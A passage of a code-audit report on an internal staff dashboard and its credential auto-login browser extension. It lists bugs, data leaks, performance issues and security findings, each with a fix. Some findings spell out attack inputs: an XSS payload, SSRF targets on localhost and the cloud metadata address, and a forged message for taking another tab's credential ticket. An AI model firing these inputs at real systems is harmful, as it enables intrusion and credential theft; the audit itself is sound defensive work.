**Where:** `backend/routers/it_tools_router.py:5081` — IT Tools Vault & Extension Sessions (backend) · **Exposure:** authenticated · **Effort:** S

**Evidence**
```python
tool = (db.query(ITPortalTool).filter(ITPortalTool.id == tool_id, ITPortalTool.is_active == True)
        .with_for_update().first())
```
**Trigger:** 30 employees launch Kling (not single-seat) at the same moment: all launches serialize on one row lock while each decrypts secrets and writes an audit row.

**Impact:** Launch latency grows linearly with concurrent launchers, and pooled connections are held while waiting.

**Fix:** Lock only when tool.single_seat is true; otherwise use a plain SELECT.

**Verify:** Load test: 30 concurrent launches; compare p95 before and after.

---

#### BUG-011 · Read-receipt check-then-insert races into unique-constraint 500s; the client fires delivered and read concurrently _(verifier changed severity from medium)_
**Severity:** low · **Confidence:** confirmed · **Category:** bug · **CWE:** CWE-362  
**Where:** `backend/routers/groups_router.py:410` — Messaging & Notifications (backend) · **Exposure:** authenticated · **Effort:** S
**Also at:** `backend/routers/groups_router.py:363-372`, `backend/routers/direct_messages_router.py:266-323`, `my-dashboard/src/components/leftsidebar/compofleftsidebar/messagesystem/GroupMessagePanel.jsx:1429-1430,1528-1529`, `backend/models_new.py:1597 unique (message_scope,message_id,user_id)`

**Evidence**
```python
existing_receipts = db.query(ChatMessageReadReceipt).filter(...).all()
...
if missing_rows:
    db.bulk_insert_mappings(ChatMessageReadReceipt, [...])
```
**Trigger:** A new message arrives; the panel calls acknowledgeGroupMessagesDelivered(groupId) and acknowledgeGroupMessagesRead(groupId) back to back without awaiting. Both requests see no receipt for the new message and both insert, so one hits IntegrityError on ux_chat_message_read_receipts_scope_message_user and returns 500 with its transaction rolled back.

**Impact:** Intermittent 500s on every new message, lost receipt updates for that call, a noisy Server Errors log.

**Fix:** Postgres upsert: insert(ChatMessageReadReceipt).values(rows).on_conflict_do_update(index_elements=[scope,message_id,user_id], set_ coalescing delivered_at/seen_at). Frontend: await delivered before read, or call only mark-read.

**Verify:** Fire both endpoints concurrently 50 times; expect zero 500s and one receipt row per message.

**Adversarial check:** downgraded — The check-then-insert race (groups_router.py:362-421) is real, but the losing request just fails and the next delivered/read call inserts the receipt. Only the UI receipt state is briefly wrong.

---

#### BUG-023 · Task chat panel shows the previous task's comments or history when you switch tasks quickly
**Severity:** low · **Confidence:** confirmed · **Category:** bug · **CWE:** CWE-362  
**Where:** `my-dashboard/src/components/leftsidebar/compofleftsidebar/messagesystem/TaskChatPanel.jsx:155` — Messaging UI (frontend) · **Exposure:** authenticated · **Effort:** S
**Also at:** `my-dashboard/src/components/leftsidebar/compofleftsidebar/messagesystem/TaskChatPanel.jsx:182`

**Evidence**
```jsx
const response = await taskAPI.getComments(taskId, {...});
const nextComments = response.comments || [];
setComments(nextComments);
setSeenBy(nextSeenBy);
```
**Trigger:** Open the chat for task A, then open task B before A's getComments returns. B's request resolves first and A's late response then overwrites the state. The panel shows A's thread and seen-by under B's header until the next refresh (up to 3 min), and a reply typed there posts to B.

**Impact:** Out-of-order response breaks 'the panel shows the thread of the selected task'. The user may reply in the wrong context.

**Fix:** Keep a taskIdRef updated every render. After the await, return early if taskIdRef.current !== the requested taskId. Or pass an AbortController signal and abort it in the effect cleanup. Do the same in loadHistory.

**Verify:** Mock getComments with a 1 s delay for task 1 and 0 ms for task 2, switch 1 to 2, and assert task 1's comments are never rendered.

---

#### BUG-026 · Databank 'load more' response from an old filter is merged into the new filter's results
**Severity:** low · **Confidence:** confirmed · **Category:** bug · **CWE:** CWE-362  
**Where:** `my-dashboard/src/components/leftsidebar/compofleftsidebar/trending/TrendingsPanel.jsx:869` — Tasks UI (frontend) · **Exposure:** authenticated · **Effort:** S

**Evidence**
```jsx
setAssets((prev) =>
  Array.from(new Map([...prev, ...nextRows].map((asset) => [asset.id, asset])).values())
);
setNextCursor(res?.nextCursor || null);
```
**Trigger:** Scroll to trigger loadMoreAssets, then change the media/department filter or search before it returns. The new initial load (guarded by 'cancelled') finishes first, then the unguarded load-more appends old-filter rows and replaces nextCursor with the old query's cursor.

**Impact:** The grid mixes assets that don't match the selected filter, and later pages follow the wrong cursor. Breaks 'the list matches the active filters'.

**Fix:** Snapshot a filter key (filter, departmentFilter, search, sortBy) at request time, keep a ref to the current key, and drop the response when the keys differ. Or abort the load-more in the filter effect's cleanup.

**Verify:** Delay getTaskAssets for the load-more call, change the filter, and assert assets only contain rows of the new media_type.

---

#### LEAK-011 · Task draft (title, details, assignees) left in un-namespaced localStorage after logout
**Severity:** low · **Confidence:** confirmed · **Category:** leak-secret · **CWE:** CWE-922  
**Where:** `my-dashboard/src/components/leftsidebar/compofleftsidebar/asigntask/AssignTaskModal.jsx:1095` — Tasks UI (frontend) · **Exposure:** authenticated · **Effort:** S
**Also at:** `my-dashboard/src/context/AuthContext.jsx:328`, `my-dashboard/src/services/api.js:1645`

**Evidence**
```jsx
localStorage.setItem('taskDraft', JSON.stringify({
  ...draftFormData,
  __draftId: activeDraftId,
```
**Trigger:** User A autosaves a draft on a shared PC and logs out. logout() never clears taskDraft, and the key is not scoped to the user. The task content persists indefinitely and can be read by the next user or any XSS. Nothing reads it back except delete handling (loadLatestDraft is never called).

**Impact:** Confidential task details stay on the device after logout. Breaks 'logout removes the user data from the browser'.

**Fix:** Drafts are already saved to the server, so drop the localStorage write. Otherwise key it as taskDraft:<userId> and remove it in logout(). Also call queryClient.clear() on logout.

**Verify:** Save a draft, log out, and check that localStorage has no taskDraft key.

---

#### MNT-001 · ChatGPT MAIN-world raw-frame archive (3000 untruncated frames) and export/clear hooks are always on and exposed on window
**Severity:** low · **Confidence:** confirmed · **Category:** maintainability · **CWE:** CWE-489  
**Where:** `browser-extension/tool-hub-autologin-updater-test/content-chatgpt-network.js:423` — Extension Capture Scripts (frontend) · **Exposure:** authenticated · **Effort:** S

**Evidence**
```js
const MAX_ARCHIVED_FRAMES = 3000;
const rawFrameArchive = [];
...
window.__rmwRawFrameArchive = rawFrameArchive;
window.__rmwExportRawFrames = () => { ... }
```
**Trigger:** Every ChatGPT tab archives up to 3000 SSE frames in page memory regardless of the debug flag, and exposes them plus __rmwClearRawFrameArchive to page scripts and any third-party script on chatgpt.com.

**Impact:** Extra memory per tab and a page-visible fingerprint/debug surface in production; page scripts can read or clear the archive.

**Fix:** Only archive when debugEnabled (synced via CHATGPT_CAPTURE_FLAGS_SYNC) and expose the export hook only in DEBUG mode.

**Verify:** With debug off, window.__rmwRawFrameArchive is undefined in a chatgpt.com tab.

---

#### SEC-047 · No Content-Security-Policy on the SPA
**Severity:** low · **Confidence:** confirmed · **Category:** security · **CWE:** CWE-1021  
**Where:** `my-dashboard/index.html:14` — Frontend Auth & API Client (frontend) · **Exposure:** public · **Effort:** M
**Also at:** `my-dashboard/public/_redirects`, `my-dashboard/vite.config.js:1`

**Evidence**
```
<script>
  (function () { var storageKey = 'rmw-dashboard-theme'; ...
// no CSP meta tag, no _headers file, no CSP set in vite or wrangler config
```
**Trigger:** Any injection (SEC-F02) can run inline or remote scripts freely and send data to any origin.

**Impact:** Removes the defence that would contain SEC-F02 and SEC-F01.

**Fix:** Serve a CSP header from the host or Cloudflare (public/_headers): default-src self; script-src self plus a hash for the theme script; connect-src self, the API origin and its wss host; img-src self data: https:; frame-ancestors none. Move the two inline theme scripts into a hashed or external file.

**Verify:** curl -I on the dashboard shows content-security-policy, and the browser console reports no CSP violations during a full click-through.

---

#### SEC-055 · Blind SSRF via the web-push subscription endpoint (any URL; server POSTs to it)
**Severity:** low · **Confidence:** likely · **Category:** security · **CWE:** CWE-918  
**Where:** `backend/routers/tasks_router.py:8315` — Tasks API (backend) · **Exposure:** authenticated · **Effort:** S
**Also at:** `backend/routers/tasks_router.py:514`, `backend/routers/tasks_router.py:8280`

**Evidence**
```python
endpoint = subscription_payload.endpoint.strip()
...
webpush(subscription_info={"endpoint": endpoint, ...}, timeout=...)
```
**Trigger:** An authenticated user subscribes with endpoint http://127.0.0.1:8000/... or http://169.254.169.254/..., then calls POST /api/tasks/notifications/push/test; the server POSTs to that URL.

**Impact:** Breaks the invariant: the server only talks to real push services. Blind POSTs (encrypted body) reach internal hosts/ports; the stored failure status code allows port probing.

**Fix:** Require https endpoints whose host matches known push services (fcm.googleapis.com, *.push.services.mozilla.com, *.notify.windows.com, web.push.apple.com) and reject private IPs.

**Verify:** Test: subscribing with http://127.0.0.1 returns 400.

---

#### BUG-009 · Kling usage-report excludes every generate_click with NULL source: NOT(a AND b) is NULL in SQL _(verifier changed severity from medium)_
**Severity:** low · **Confidence:** likely · **Category:** bug · **CWE:** CWE-1025  
**Where:** `backend/routers/it_tools_router.py:5294` — IT Tools Vault & Extension Sessions (backend) · **Exposure:** authenticated · **Effort:** S
**Also at:** `backend/routers/it_tools_router.py:5341-5344`, `backend/routers/it_tools_router.py:5514-5517`

**Evidence**
```python
.filter(~and_(
    ITPortalToolUsageEvent.event_type == 'generate_click',
    ITPortalToolUsageEvent.source == 'expected_credit_lock',
))
```
**Trigger:** A generate_click with source NULL (older rows, or a payload without source, since _normalize_usage_text returns None): TRUE AND NULL = NULL, NOT NULL = NULL, so the row is dropped.

**Impact:** The intent was to exclude only unconfirmed credit-lock clicks. Instead all source-less clicks vanish from the per-user credit totals, the summary and the Kling export, so spend is under-reported.

**Fix:** Use func.coalesce(source, '') == 'expected_credit_lock' inside the and_, via one shared helper used in all three places.

**Verify:** SELECT count(*) FROM it_portal_tool_usage_events WHERE event_type='generate_click' AND source IS NULL. A test row must appear in the report summary.

**Adversarial check:** downgraded — The SQL semantics are real, but the current extension always sends a source (dom_balance_fallback, content-kling.js:3459). Only legacy rows or payloads without a source are dropped.

---

#### BUG-022 · Generation claim is check-then-act without a row lock: two users can both 'win' a claim
**Severity:** low · **Confidence:** likely · **Category:** bug · **CWE:** CWE-362  
**Where:** `backend/routers/generation_records_router.py:1213` — Generation Records, AI Library & Data Export (backend) · **Exposure:** authenticated · **Effort:** S

**Evidence**
```python
if generation.ownership_status == 'resolved': ... 409
generation.owner_user_id = current_user.id
generation.ownership_status = 'resolved'
db.commit()
```
**Trigger:** Two employees claim the same unknown card at once: both read 'unknown', both get 200, and the last write wins.

**Impact:** First-claim-wins is not enforced, and claimHistory is overwritten.

**Fix:** Use with_for_update(), or a conditional UPDATE ... WHERE ownership_status <> 'resolved' that returns 409 when rowcount == 0.

**Verify:** Two-session test: the second claimer gets 409.

---

#### BUG-028 · create_task can return 400 after the task is already committed, and there is no idempotency key, so a retry creates a duplicate
**Severity:** low · **Confidence:** likely · **Category:** bug · **CWE:** CWE-754  
**Where:** `backend/routers/tasks_router.py:4346` — Tasks API (backend) · **Exposure:** authenticated · **Effort:** S
**Also at:** `backend/routers/tasks_router.py:4346-4354`, `backend/routers/tasks_router.py:4356-4361`, `backend/routers/tasks_router.py:4040-4050 (an auto-generated number gets a suffix instead of being rejected)`

**Evidence**
```python
db.commit()
await invalidate_task_lane_b_cache()
db.refresh(new_task)
return {..., 'data': serialize_task(new_task, db, current_user)}
except Exception as exc:
    db.rollback()
    raise HTTPException(status_code=400, detail=str(exc))
```
**Trigger:** Under pool pressure (DB_POOL_TIMEOUT=5), the refresh or serialize queries after the commit time out. The handler returns 400 with raw SQLAlchemy text, although the task and its notifications are already committed and pushed. The user clicks Create again and gets a second task with a suffixed number.

**Impact:** Breaks the invariant that a failed response means nothing happened: duplicate tasks and notifications, and internal error text shown to users.

**Fix:** Accept an optional Idempotency-Key, stored unique on Task, and return the existing task on replay. Keep the post-commit work out of the except-to-400 mapping, and return a generic error message.

**Verify:** Test: patch serialize_task to raise after the commit. The response must not be 400, and a replay with the same key must return the same task id.

---

#### LEAK-006 · Auto-login MutationObservers on document.body subtree and 4s keep-alive intervals are never disconnected after login settles
**Severity:** low · **Confidence:** likely · **Category:** leak-resource · **CWE:** CWE-772  
**Where:** `browser-extension/tool-hub-autologin-updater-test/content-figma.js:1161` — Extension Auto-login Scripts (frontend) · **Exposure:** authenticated · **Effort:** S
**Also at:** `browser-extension/tool-hub-autologin-updater-test/content-envato.js:736-738`, `browser-extension/tool-hub-autologin-updater-test/content-grammarly.js:1201-1203`, `browser-extension/tool-hub-autologin-updater-test/content-semrush.js:1177-1179`, `browser-extension/tool-hub-autologin-updater-test/content-microsoft.js (observer, no disconnect)`, `browser-extension/tool-hub-autologin-updater-test/content-figma.js:155 (launch keep-alive interval, never cleared)`

**Evidence**
```js
STATE.observer = new MutationObserver(() => handleMutations());
STATE.observer.observe(document.body || document.documentElement, { childList: true, subtree: true });
STATE.keepAliveTimer = window.setInterval(() => scheduleAttempt(0), KEEP_ALIVE_MS);
```
**Trigger:** Launch Figma/Grammarly/Semrush, sign in, then work in the SPA for hours: every DOM mutation (very frequent on a Figma canvas) still invokes the observer callback and the 4s interval keeps firing, although STATE.settled makes both no-ops.

**Impact:** Wasted CPU on heavy long-lived SPA tabs for the life of the tab; small but constant overhead on the tools staff use most.

**Fix:** When STATE.settled becomes true, call STATE.observer.disconnect() and clearInterval(STATE.keepAliveTimer); re-attach only on SPA navigation back to a login route.

**Verify:** Performance panel on a signed-in Figma file: samples attributed to content-figma.js drop to ~0 after the fix.

---

#### PERF-009 · Every task mutation runs 9 full-keyspace Redis SCANs inline before responding
**Severity:** low · **Confidence:** likely · **Category:** performance · **CWE:** CWE-1050  
**Where:** `backend/routers/tasks_router.py:85` — Tasks API (backend) · **Exposure:** authenticated · **Effort:** S
**Also at:** `backend/utils/cache.py:105-117`, `20 call sites of invalidate_task_lane_b_cache in backend/routers/tasks_router.py`

**Evidence**
```python
await invalidate_pattern(TASK_ALL_CACHE_PATTERN)
await invalidate_pattern(TASK_UNREAD_CACHE_PATTERN)
... (9 patterns)
# invalidate_pattern: async for key in redis_client.scan_iter(match=pattern)
```
**Trigger:** Redis also holds sessions; scan_iter uses COUNT 10, so with 10k keys each pattern is about 1000 round trips, about 9000 per approve or submit, awaited before the response. It also wipes every user's cached lists on any change.

**Impact:** Write latency grows with total Redis keys rather than with the request; cache hit rate is near zero under steady task activity.

**Fix:** Use versioned namespaces (INCR cache:ver:tasks, include the version in the key) so invalidation is one O(1) call; or SCAN with count=1000 in a background task after responding.

**Verify:** Seed 10k keys in local Redis and time approve_task before and after.

---

#### LEAK-010 · The session-expiry redirect skips web-push cleanup, so a shared PC keeps showing the previous user's notifications
**Severity:** low · **Confidence:** likely · **Category:** leak-secret · **CWE:** CWE-613  
**Where:** `my-dashboard/src/services/api.js:425` — Realtime, Push & Activity Hooks (frontend) · **Exposure:** authenticated · **Effort:** S
**Also at:** `my-dashboard/src/context/AuthContext.jsx:331-335`, `my-dashboard/src/hooks/useWebPushNotifications.js:236-248`

**Evidence**
```js
clearStoredSessionToken();
console.log(...redirecting to login);
window.location.href = '/login';
// only AuthContext.logout() calls cleanupWebPushSubscription({ removeServerSubscription: true })
```
**Trigger:** User A's session expires or is revoked, and a 401 hard-redirects to /login. A's push subscription stays active on the server and in the browser, so push-sw.js keeps showing A's task and message titles as OS notifications on that PC until someone else logs in there.

**Impact:** A's task and chat previews are shown to whoever uses that PC next, which matters for shared office machines.

**Fix:** On the global 401 path, call cleanupWebPushSubscription({ removeServerSubscription: false, removeBrowserSubscription: true }) before redirecting. On the server, deactivate a user's push subscriptions when their sessions are revoked or expire.

**Verify:** Expire the session and trigger a task notification for A: no OS notification appears, and pushManager.getSubscription() returns null.

---

#### PERF-006 · Login page loads the whole dashboard bundle: Dashboard, Leftside and the large panels are imported eagerly
**Severity:** low · **Confidence:** likely · **Category:** performance · **CWE:** CWE-1050  
**Where:** `my-dashboard/src/components/leftsidebar/Leftside.jsx:10` — Frontend Shell & Shared UI (frontend) · **Exposure:** public · **Effort:** M
**Also at:** `my-dashboard/src/App.jsx:15`, `my-dashboard/src/components/leftsidebar/Leftside.jsx:19`, `my-dashboard/src/components/leftsidebar/Leftside.jsx:21`, `my-dashboard/src/pages/Dashboard.jsx:4`, `my-dashboard/vite.config.js:5`

**Evidence**
```jsx
import GroupMessagePanel from './compofleftsidebar/messagesystem/GroupMessagePanel';   // 3957 lines
import AssignTaskModal from './compofleftsidebar/asigntask/AssignTaskModal';          // 2616 lines
// App.jsx: import Dashboard from './pages/Dashboard';  (not lazy)
```
**Trigger:** A cold visit to /login downloads and parses the entry chunk, which includes the chat, assign, inbox, tracking and outbox panels and react-markdown/remark-gfm (through AIAssistant/ChatWindow). Reports, the workspace and Trendings are correctly lazy.

**Impact:** Slower first paint on login and mobile. Breaks 'code is loaded when its panel opens'.

**Fix:** Make Dashboard lazy in App.jsx, and lazy() GroupMessagePanel, AssignTaskModal, InboxPanel, TrackingPanel, OutboxModal and ChatWindow the same way TrendingsPanel is. Optionally add manualChunks for vendor libraries.

**Verify:** Run npx vite build and compare the index-*.js size before and after (or use rollup-plugin-visualizer).

---

#### SEC-045 · Background trusts message.tabId over sender.tab.id for credential/OTP/TOTP/auth-link requests (confused deputy)
**Severity:** low · **Confidence:** confirmed · **Category:** security · **CWE:** CWE-441  
**Where:** `browser-extension/tool-hub-autologin-updater-test/background-main.js:1879` — Extension Background & Credentials (frontend) · **Exposure:** internal · **Effort:** S
**Also at:** `browser-extension/tool-hub-autologin-updater-test/background-main.js:2145`, `browser-extension/tool-hub-autologin-updater-test/background-main.js:2193`, `browser-extension/tool-hub-autologin-updater-test/background-main.js:2233`, `browser-extension/tool-hub-autologin-updater-test/background-main.js:2934`, `browser-extension/tool-hub-autologin-updater-test/background-main.js:3061`, `browser-extension/tool-hub-autologin-updater-test/background-main.js:3092`, `browser-extension/tool-hub-autologin-updater-test/background-main.js:3124`

**Evidence**
```js
async function fetchCredential(message, senderTabId = 0, openerTabId = 0) {
  const settings = await getSettings();
  const tabId = message.tabId || senderTabId || 0;
  let directLaunch = await getActiveLaunch(tabId, message.toolSlug);
```
**Trigger:** Any content-script context (including all_frames/about:blank frames on chatgpt.com/figma.com, or a compromised renderer of any of the ~40 matched third-party sites) sends {type:'TOOL_HUB_GET_CREDENTIAL', toolSlug:'chatgpt', tabId: id_of_tab_with_fresh_launch} and consumes that tab's launch ticket to receive the credential.

**Impact:** Per-tab launch binding ('credential only for the tab launched from the dashboard') can be bypassed by any extension content context; defence-in-depth gap.

**Fix:** Use sender.tab.id whenever the message comes from a tab: const tabId = sender?.tab?.id ? senderTabId : (message.tabId || 0); and only accept message.tabId from extension pages (sender.url starts with chrome.runtime.getURL('')).

**Verify:** Unit test: handleRuntimeMessage({type:'TOOL_HUB_GET_CREDENTIAL',tabId:99}, {tab:{id:5}}) looks up the launch for tab 5, not 99.

---

#### SEC-043 · CI/deploy hygiene: SSH deploy key handed to third-party actions pinned to mutable tags with debug on; floating Python ranges; unused python-jose 3.3.0 (known CVEs)
**Severity:** low · **Confidence:** confirmed · **Category:** security · **CWE:** CWE-829  
**Where:** `github/workflows/deploy.yml:73` — Deploy & Config (infra) · **Exposure:** internal · **Effort:** S
**Also at:** `.github/workflows/deploy.yml:83`, `backend/requirements.txt:6`, `backend/requirements.txt:4`, `render.yaml:8`

**Evidence**
```yaml
uses: appleboy/scp-action@v0.1.7
  key: secrets.SSH_PRIVATE_KEY
uses: appleboy/ssh-action@v0.1.6
  debug: true
# requirements: python-jose[cryptography]==3.3.0 (never imported; only passlib used), fastapi>=0.115.0,<1.0.0 ...
```
**Trigger:** If an appleboy tag is moved or that repo is compromised, the next push to main ships the droplet SSH key to the attacker. Every deploy pip-installs floating ranges (non-reproducible). jose is unused, so CVE-2024-33663/33664 are not reachable, but it is dead weight. autoDeploy true on render.yaml for both services.

**Impact:** Breaks the invariant: the deploy pipeline only runs reviewed code. Supply-chain risk with production SSH access.

**Fix:** Pin actions to full commit SHAs and drop debug: true; remove python-jose; add a lock file (pip-compile) and install with --require-hashes.

**Verify:** grep -E "uses: .*@[0-9a-f]{40}" deploy.yml; pip-audit -r requirements.txt.

---

#### SEC-053 · Report preview renders generated HTML in an unsandboxed srcDoc iframe and with document.write into a same-origin tab
**Severity:** low · **Confidence:** confirmed · **Category:** security · **CWE:** CWE-79  
**Where:** `my-dashboard/src/components/reports/reportBuilder/ReportBuilder.jsx:584` — Reports UI (frontend) · **Exposure:** internal · **Effort:** S
**Also at:** `my-dashboard/src/components/reports/reportBuilder/ReportBuilder.jsx:400`, `my-dashboard/src/components/reports/reportBuilder/reportTemplate.js:810`, `my-dashboard/src/components/reports/reportBuilder/reportTemplate.js:813`

**Evidence**
```jsx
<iframe ref={iframeRef} className="rb-preview-frame" title="Report preview" srcDoc={previewHtml} />
const w = window.open('', '_blank'); if (w) { w.document.open(); w.document.write(previewHtml); w.document.close(); }
// template: wordmark = '<strong>' + brand + '</strong>'  (brandName not escaped)
```
**Trigger:** The live data passed through esc() in reportTemplate.js looked correctly escaped. But the Brand name field is interpolated raw (typing <img src=x onerror=alert(document.domain)> runs script; self-XSS today). Any future esc() miss in the 970-line template becomes XSS in the app origin, because srcDoc and about:blank both inherit the dashboard origin and its stored token. The same client-built htmlSnapshot is also stored server-side and passed to WeasyPrint and the export.

**Impact:** Defence in depth: one escaping mistake equals full XSS (admin-only page). Breaks 'report HTML cannot run script'.

**Fix:** Add sandbox="allow-modals" to the preview iframe (or allow-same-origin without allow-scripts, so print still works). For Open in new tab, open a Blob URL of the HTML rather than using document.write, and add a Content-Security-Policy meta tag with script-src none to the template head. Wrap brand in esc() when building wordmark.

**Verify:** Set Brand name to <img src=x onerror=alert(1)>, generate, preview and open in a new tab: no alert. Add a test that buildReportHtml escapes branding fields.

---

#### ARCH-008 · No central authorization layer: 7 copies of the session dependency and 34 inline role checks alongside 316 Depends(require_admin)
**Severity:** low · **Confidence:** confirmed · **Category:** architecture · **CWE:** CWE-285  
**Where:** `backend/utils/permissions.py:60` — Auth & Sessions (backend) · **Exposure:** authenticated · **Effort:** M
**Also at:** `backend/utils/permissions.py:60`, `backend/routers/auth_router.py:558`, `backend/routers/tasks_router.py:1750`, `backend/routers/approvals.py:16`, `backend/routers/drafts_router.py:138`, `backend/routers/archive_router.py:17`, `backend/routers/activity_router.py:139`, `backend/routers/it_tools_router.py:2971`

**Evidence**
```python
def get_current_user_from_session(...)  # defined separately in tasks_router, approvals, drafts_router, archive_router, activity_router
# 5 call sites pass session_fingerprint=, 13 call resolve_session_user/verify_session_token
```
**Trigger:** Every new router picks one of the copies or writes its own; capture endpoints authenticate through per-event tickets instead.

**Impact:** Auth behaviour (device fingerprint, deleted-user handling, error mapping) differs by router, and CHK-01 shows that already creates an outage mode; security fixes need N edits.

**Fix:** One module (utils/permissions.py) exporting get_current_user, get_optional_user and require_roles(...); delete the copies; add a CI test that walks app.routes and fails when a non-public route lacks one of these dependencies.

**Verify:** Route-walk test asserting every APIRoute depends on permissions.get_current_user / get_optional_user or is on an explicit public allow-list.

---

#### BUG-027 · Launch-history refresh in the usage poll is not aborted, so an old response can overwrite rows for new filters
**Severity:** low · **Confidence:** confirmed · **Category:** bug · **CWE:** CWE-362  
**Where:** `my-dashboard/src/components/leftsidebar/compofleftsidebar/workspace/Tools.jsx:1719` — Workspace Tools Launcher (frontend) · **Exposure:** internal · **Effort:** S

**Evidence**
```jsx
void itToolsAPI.getLaunchHistory({
  date_from: usageFilters.dateFrom, date_to: usageFilters.dateTo, user_id: usageFilters.userId || undefined,
}).then((response) => {
  setLaunchHistoryRows(response.rows || []);
```
**Trigger:** Admin on the Credits view: the 15 s poll requests launch history for user A, then the admin switches the filter to user B. The effect re-runs and B's rows load, then A's slower response arrives and replaces them (no signal, no sequence check, no unmount guard).

**Impact:** Breaks the rule that the table matches the current filters: the admin sees another user's or another date range's launch history and may export or act on the wrong data.

**Fix:** Pass signal: controller.signal and check controller.signal.aborted before setLaunchHistoryRows, or use a request sequence ref as GenerationsBrowser does.

**Verify:** Mock getLaunchHistory so the first response is delayed, change userId, and assert the rows match the second filter.

---

#### CHK-003 · Fleet-wide fixed-interval polling: every extension polls /installs/command every 60 s (~7 queries + 1 write) and every Tools tab polls single-seat status every 6 s _(verifier changed severity from medium)_
**Severity:** low · **Confidence:** confirmed · **Category:** scalability · **CWE:** CWE-400  
**Where:** `backend/routers/extension_release_router.py:479` — Extension Release (backend) · **Exposure:** authenticated · **Effort:** M
**Also at:** `browser-extension/tool-hub-autologin-updater-test/background-updater.js:275`, `backend/routers/extension_release_router.py:479`, `my-dashboard/src/components/leftsidebar/compofleftsidebar/workspace/Tools.jsx:127`, `my-dashboard/src/components/leftsidebar/compofleftsidebar/workspace/Tools.jsx:1474`, `backend/routers/it_tools_router.py:2956`, `browser-extension/tool-hub-autologin-updater-test/background-main.js:3881`, `browser-extension/tool-hub-autologin-updater-test/background-main.js:2000`

**Evidence**
```python
chrome.alarms.create(RMW_FORCE_ALARM, { periodInMinutes: 1 });
# backend: install.last_seen_at = datetime.utcnow(); db.commit()   on every poll
const SINGLE_SEAT_STATUS_POLL_MS = 6000;
```
**Trigger:** Each signed-in Chrome sends 1 command poll/min (auth + request + install + UPDATE + latest release + min version), 7 capture-health alarms per 5 min and a single-seat heartbeat every 30 s; each visible Tools tab sends 1 status request per 6 s (~5 queries).

**Impact:** Saturates: DB write rate and worker threads. Breaks at: ~1k browsers = ~17 req/s and ~17 row UPDATEs/s just to answer 'is an update forced?', plus ~170 req/s from 1k Tools tabs; at 10k employees this is the main load on 2 workers x 40 threads, while a websocket to each client already exists.

**Fix:** Push instead of poll: send force-update and seat-lock changes over the existing /ws/notifications and presence sockets; lengthen the alarm to 5-15 min with jitter as a fallback. Make the command endpoint read-mostly (update last_seen_at only WHERE last_seen_at < now() - interval '10 min') and cache _latest_release/_min_version for 30 s. Back the Tools poll off to 30 s when nothing changed.

**Verify:** k6: 1000 VUs each calling GET /api/extension-release/installs/command once per 60 s with 0-60 s jitter for 10 min; record p95 and pg_stat_statements calls/s before and after.

**Adversarial check:** downgraded — The Tools poll runs only while the tab is visible and the Tools view is active (Tools.jsx:1470-1478), and the force-command poll is once a minute per install. At internal-staff scale that is a few requests per second, not a choke point.

---

#### LEAK-007 · Extension release signing key written to disk unencrypted
**Severity:** low · **Confidence:** confirmed · **Category:** leak-secret · **CWE:** CWE-312  
**Where:** `browser-extension/release_extension.py:80` — Extension Release (backend) · **Exposure:** internal · **Effort:** S
**Also at:** `browser-extension/release_extension.py:45`

**Evidence**
```python
key_path.write_bytes(key.private_bytes(serialization.Encoding.PEM, serialization.PrivateFormat.PKCS8,
                                       serialization.NoEncryption()))
```
**Trigger:** Anyone (malware, a backup, a synced home folder) who reads ~/.rmw-extension-signing/private_key.pem on the publisher's machine can sign a malicious extension.zip. Every installed extension would then auto-install it, and it would receive the decrypted tool credentials.

**Impact:** The signature check, done on both server and client and otherwise solid, depends entirely on this one file. If the key leaks, an attacker can push signed code to every employee's browser (after also getting admin upload access or a MITM position).

**Fix:** Encrypt the PEM with a passphrase (BestAvailableEncryption) and prompt for it at sign time, or keep the key in an OS keychain or hardware token.

**Verify:** Run init-key, then openssl pkey -in private_key.pem -noout prompts for a passphrase.

---

#### PERF-008 · Flow/Suno balance POSTs decrypt every company credential on every page load to find the signed-in account
**Severity:** low · **Confidence:** confirmed · **Category:** performance · **CWE:** CWE-1050  
**Where:** `backend/routers/it_tools_router.py:3536` — IT Tools Vault & Extension Sessions (backend) · **Exposure:** authenticated · **Effort:** M
**Also at:** `backend/routers/suno_balance_router.py:73-76`

**Evidence**
```python
for credential in _list_active_company_credential_records(db, tool_id):
    stored = decrypt_secret(credential.login_identifier_encrypted)
```
**Trigger:** Suno calls billing/info on every page, so each navigation POSTs a balance, which runs N Fernet decrypts and a full credential scan.

**Impact:** CPU and DB work per request grows with the number of accounts, on a hot extension path.

**Fix:** Store an HMAC of the normalized login in an indexed column and look it up directly.

**Verify:** Count decrypt_secret calls per request (expect 0 after the fix).

---

#### PERF-010 · Admin polling in Tools and capture centers keeps running in hidden tabs and minimized windows, with no in-flight guard
**Severity:** low · **Confidence:** confirmed · **Category:** performance · **CWE:** CWE-400  
**Where:** `my-dashboard/src/components/leftsidebar/compofleftsidebar/workspace/Tools.jsx:1735` — Workspace Tools Launcher (frontend) · **Exposure:** internal · **Effort:** S
**Also at:** `my-dashboard/src/components/leftsidebar/compofleftsidebar/workspace/tabs/freepik-capture/FreepikExplorerBody.jsx:123`, `my-dashboard/src/components/leftsidebar/compofleftsidebar/workspace/tabs/heygen-capture/HeygenExplorerBody.jsx:92`, `my-dashboard/src/components/leftsidebar/compofleftsidebar/workspace/tabs/higgsfield-capture/HiggsfieldExplorerBody.jsx:…`, `my-dashboard/src/components/leftsidebar/compofleftsidebar/workspace/tabs/envato-capture/EnvatoExplorerBody.jsx:95`, `my-dashboard/src/components/leftsidebar/compofleftsidebar/workspace/tabs/chatgpt-capture/ChatGptExplorerBody.jsx:59`, `my-dashboard/src/components/leftsidebar/compofleftsidebar/workspace/tabs/chatgpt-capture/LiveActivityFeed.jsx:67`, `my-dashboard/src/components/leftsidebar/compofleftsidebar/workspace/tabs/freepik-capture/DeveloperToolsDrawer.jsx:212`

**Evidence**
```jsx
const intervalId = window.setInterval(() => {
  refreshUsage();
}, USAGE_REPORT_REFRESH_MS);   // 15 s, no visibilityState check
// ExplorerBody: window.setInterval(() => fetchMetrics({ silent: true }), METRICS_REFRESH_MS);  // 20 s
// LiveActivityFeed: window.setInterval(poll, 8000)
```
**Trigger:** An admin leaves Workspace open or minimized on Credits or a capture center in a background tab all day. Per tab, the usage report and launch-history aggregates run every 15 s, metrics every 20 s and the live feed every 8 s. The single-seat poll (Tools.jsx:1474) already skips hidden tabs; these polls don't.

**Impact:** Steady aggregate-query load on the single API instance, multiplied by every admin tab, with no benefit while nobody is looking.

**Fix:** Add a document.visibilityState === hidden early return and an in-flight ref to each poll (copy the refreshToolsQuietly pattern), or move them to react-query with refetchInterval and refetchIntervalInBackground false.

